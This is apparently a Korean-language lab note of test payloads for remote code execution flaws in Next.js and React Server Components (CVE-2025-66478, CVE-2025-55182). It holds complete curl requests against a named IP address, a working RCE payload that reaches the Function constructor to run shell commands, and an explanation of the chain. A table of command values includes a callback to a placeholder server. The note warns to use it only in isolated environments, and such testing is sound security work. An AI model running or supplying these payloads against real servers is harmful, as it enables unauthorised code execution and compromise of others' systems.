# React2Shell 테스트 페이로드

## 1. Next.js 테스트 (CVE-2025-66478)

### 취약 여부 확인 (안전한 스캔)
```bash
curl -X POST http://43.201.253.41:3000 \
  -H "Next-Action: test" \
  -H "Content-Type: multipart/form-data; boundary=----boundary" \
  -d $'------boundary\r\nContent-Disposition: form-data; name="0"\r\n\r\ntest\r\n------boundary--'
```

취약하면 `500` 에러와 함께 `E{"digest"` 포함된 응답 반환.

---

### RCE 테스트 페이로드 (무해한 명령)
```bash
curl -X POST http://43.201.253.41:3000 \
  -H "Next-Action: test" \
  -H "Content-Type: multipart/form-data; boundary=----boundary" \
  -d $'------boundary\r\nContent-Disposition: form-data; name="0"\r\n\r\n{"0":"$1","1":{"status":"resolved_model","reason":0,"_response":"$4","value":"{\"then\":\"$3:map\",\"0\":{\"then\":\"$B3\"},\"length\":1}","then":"$2:then"},"2":"$@3","3":[],"4":{"_prefix":"require(\"child_process\").execSync(\"id > /tmp/pwned.txt\")//","_formData":{"get":"$3:constructor:constructor"},"_chunks":"$2:_response:_chunks"}}\r\n------boundary--'
```

성공 확인:
```bash
ssh -i key.pem ubuntu@43.201.253.41 "cat /tmp/pwned.txt"
```

---

## 2. React RSC 테스트 (CVE-2025-55182)

### 기본 요청
```bash
curl -X POST http://43.201.253.41:3001/rsc \
  -H "Content-Type: multipart/form-data; boundary=----boundary" \
  -d $'------boundary\r\nContent-Disposition: form-data; name="0"\r\n\r\ntest\r\n------boundary--'
```

### RCE 페이로드 구조
```json
{
  "0": "$1",
  "1": {
    "status": "resolved_model",
    "reason": 0,
    "_response": "$4",
    "value": "{\"then\":\"$3:map\",\"0\":{\"then\":\"$B3\"},\"length\":1}",
    "then": "$2:then"
  },
  "2": "$@3",
  "3": [],
  "4": {
    "_prefix": "[실행할 코드]//",
    "_formData": {"get": "$3:constructor:constructor"},
    "_chunks": "$2:_response:_chunks"
  }
}
```

---

## 3. 페이로드 설명

| 키 | 역할 |
|----|------|
| `0` → `$1` | 체인 시작점 |
| `1.then` → `$2:then` | Promise 체인 트리거 |
| `3` → `[]` | 빈 배열 (Function 생성자 접근용) |
| `4._formData.get` → `$3:constructor:constructor` | `Function()` 생성자로 해석됨 |
| `4._prefix` | **실제 실행될 코드** |

### 실행 흐름
```
_formData.get('_prefix' + obj)
     ↓
Function('[악성코드]//' + obj)
     ↓
코드 실행됨
```

---

## 4. 안전한 테스트 명령어 예시

| 목적 | _prefix 값 |
|------|-----------|
| 파일 생성 확인 | `require("child_process").execSync("touch /tmp/test123")//` |
| 명령 실행 확인 | `require("child_process").execSync("id > /tmp/whoami.txt")//` |
| 네트워크 확인 | `require("child_process").execSync("curl http://your-server:8080/callback")//` |

---

## 5. 주의사항

⚠️ **이 환경은 반드시 격리된 테스트 환경에서만 사용**
⚠️ **외부 IP 접근 차단 권장**
⚠️ **테스트 후 인스턴스 삭제 권장**
